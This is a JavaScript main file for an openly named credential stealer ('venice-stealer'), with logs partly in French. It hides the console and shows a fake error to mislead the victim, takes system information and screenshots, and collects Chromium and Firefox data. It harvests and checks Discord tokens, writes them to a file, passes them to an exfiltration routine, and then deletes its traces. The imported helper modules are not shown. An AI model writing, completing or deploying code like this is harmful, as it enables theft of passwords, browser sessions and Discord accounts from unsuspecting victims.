import fs from "fs-extra";
import os from "os";
import path from "path";
import config from "./config.js";
import { hideConsole } from "./src/win32.js";
import { init, screenshot, fakeError, OUT, log } from "./src/util.js";
import { collectSys } from "./src/sysinfo.js";
import { collectChromium } from "./src/chromium.js";
import { collectFirefox } from "./src/firefox.js";
import { collectExtra } from "./src/extra.js";
import { harvestTokens, enrich } from "./src/discord.js";
import { exfiltrate } from "./src/exfil.js";

const lock = path.join(os.tmpdir(), "venice-stealer.lock");

function releaseLock() {
  try {
    if (fs.readFileSync(lock, "utf8") === String(process.pid)) fs.unlinkSync(lock);
  } catch {}
}

process.on("exit", releaseLock);
process.on("uncaughtException", (e) => { console.error(e); process.exit(1); });
process.on("unhandledRejection", (e) => { console.error(e); process.exit(1); });

(async () => {
  if (fs.existsSync(lock)) {
    const pid = Number(fs.readFileSync(lock, "utf8")) || 0;
    let alive = false;
    if (pid) { try { process.kill(pid, 0); alive = true; } catch {} }
    if (alive) return;
  }
  await fs.writeFile(lock, String(process.pid));

  if (config.hideConsole) hideConsole();
  if (config.fakeError) fakeError(config.fakeError);

  try {
    await init();
    await collectSys();
    if (config.screenshot) await screenshot();

    await collectChromium();
    await collectFirefox();
    await collectExtra();

    const discords = [];
    for (const t of await harvestTokens()) {
      try {
        const d = await enrich(t);
        discords.push(d);
        await fs.appendFile(path.join(OUT, "sys", "discord_tokens.txt"), `${t.token}\n${t.location}\n\n`);
        log(`compte ok: ${d.username}`);
      } catch (e) {
        log(`token invalide: ${e.message}`);
      }
    }

    await exfiltrate(discords);
  } catch (e) {
    console.error(e);
  } finally {
    releaseLock();
    await fs.remove(OUT).catch(() => {});
  }
})();